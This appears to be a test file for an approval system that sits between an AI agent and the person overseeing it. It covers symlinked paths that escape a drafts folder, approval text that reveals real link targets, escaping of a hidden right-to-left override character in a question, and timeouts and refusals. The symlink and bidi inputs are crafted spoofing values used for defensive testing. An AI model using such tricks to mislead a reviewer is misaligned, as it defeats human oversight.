    await fs.symlink('x.html', path.join(draftsDir(), 'y.html'));
    await fs.symlink('x.html', path.join(draftsDir(), 'y.test.ts'));
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/x.html' }, root)).toBe(true);
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/y.html' }, root)).toBe(false);
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/y.test.ts' }, root)).toBe(false);
  });

  it('still takes a new draft for a draft', () => {
    expect(isDraftChange('Write', { file_path: '.canvas/drafts/new.html' }, root)).toBe(true);
  });

  it('says where a link really goes, for the person deciding', async () => {
    const outside = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-outside-')));
    await fs.writeFile(path.join(outside, 'target.ts'), 'x');
    await fs.symlink(path.join(outside, 'target.ts'), path.join(root, 'config.ts'));
    const detail = approvalDetail({ file_path: 'config.ts', content: 'y' }, root);
    expect(detail.split('\n')[0]).toContain(path.join(outside, 'target.ts'));
    await fs.rm(outside, { recursive: true, force: true });
  });

  it("says so if a link's target isn't there yet", async () => {
    await fs.symlink('../gone.ts', path.join(root, 'config.ts'));
    expect(approvalDetail({ file_path: 'config.ts', content: 'y' }, root).split('\n')[0]).toContain('a link');
  });

  it("doesn't mention links when there are none", () => {
    expect(approvalDetail({ file_path: 'src/a.ts', content: 'y' }, root).split('\n')[0]).toBe(path.join('src', 'a.ts'));
  });
});

describe('a question for the person', () => {
  const input = {
    questions: [
      { question: 'Which\u202e?', options: [{ label: 'A' }, { label: 'B' }], multiSelect: false },
      { question: 'What else?', options: [{ label: 'C' }, { label: 'D' }], multiSelect: true },
    ],
    metadata: { source: 'x' },
  };
  const answers = [
    { picks: [], text: 'Neither' },
    { picks: [0, 1], text: '' },
  ];
  const ask = (run: ReturnType<typeof oneRun>['run'], asked: object = input, offerRun = true) =>
    run.request('AskUserQuestion', asked as Record<string, unknown>, undefined, offerRun);

  it('goes back to the run with the answers under its own words, and shows what they hide', async () => {
    const { approvals, run } = oneRun();
    const decision = ask(run);
    await Promise.resolve();
    const [asked] = approvals.list();
    expect(asked.questions?.map((q) => q.question)).toEqual(['Which\\u{202e}?', 'What else?']);
    expect(asked.forRun).toBeUndefined();
    expect(approvals.answerQuestion(asked.id, answers)).toEqual({
      turn: 'r1',
      answered: [
        { question: 'Which\u202e?', answer: 'Neither' },
        { question: 'What else?', answer: 'C, D' },
      ],
    });
    expect(await decision).toEqual({
      behavior: 'allow',
      updatedInput: { ...input, answers: { 'Which\u202e?': 'Neither', 'What else?': 'C, D' } },
    });
    expect(approvals.answerQuestion(asked.id, answers)).toBeNull();
  });

  it('is never answered by a yes, and goes on waiting for an answer to all of it', async () => {
    const { approvals, run } = oneRun();
    const decision = ask(run);
    await Promise.resolve();
    const [{ id }] = approvals.list();
    expect(approvals.answer(id, true)).toBe(false);
    expect(approvals.answer(id, true, true)).toBe(false);
    expect(approvals.answerQuestion(id, answers.slice(0, 1))).toBeNull();
    expect(approvals.list()).toHaveLength(1);
    expect(approvals.answer(id, false)).toBe(true);
    expect(await decision).toEqual({ behavior: 'deny', message: expect.stringContaining('sensible choice') });
  });

  it('takes no answer for something that asks for a yes', async () => {
    const { approvals, run } = oneRun();
    run.request('Bash', { command: 'ls' });
    await Promise.resolve();
    const [{ id }] = approvals.list();
    expect(approvals.answerQuestion(id, answers)).toBeNull();
    expect(approvals.list()).toHaveLength(1);
  });

  it('is refused unasked when it can’t be shown, when the run is over, or by a rule of the person’s own', async () => {
    const { approvals, run } = oneRun();
    expect(await ask(run, { questions: [] })).toMatchObject({ behavior: 'deny' });
    const ruled = approvals.of('r2', { count: 1, refuses: (tool) => tool === 'AskUserQuestion' });
    expect(await ask(ruled)).toMatchObject({ behavior: 'deny' });
    approvals.endRun('r1', 'Stopped.');
    expect(await ask(run)).toMatchObject({ behavior: 'deny' });
    expect(approvals.list()).toEqual([]);
  });

  it('tells the run to go on by itself when nobody answers in time', async () => {
    vi.useFakeTimers();
    const { run } = oneRun(() => {}, 1000);
    const decision = ask(run);
    await vi.advanceTimersByTimeAsync(1000);
    expect(await decision).toEqual({ behavior: 'deny', message: expect.stringContaining('say what you assumed') });
    vi.useRealTimers();
  });

  it('is a tool like any other from an agent whose tool it isn’t', async () => {
    const { approvals, run } = oneRun();
    ask(run, input, false);
    await Promise.resolve();
    expect(approvals.list()[0].questions).toBeUndefined();
  });
});
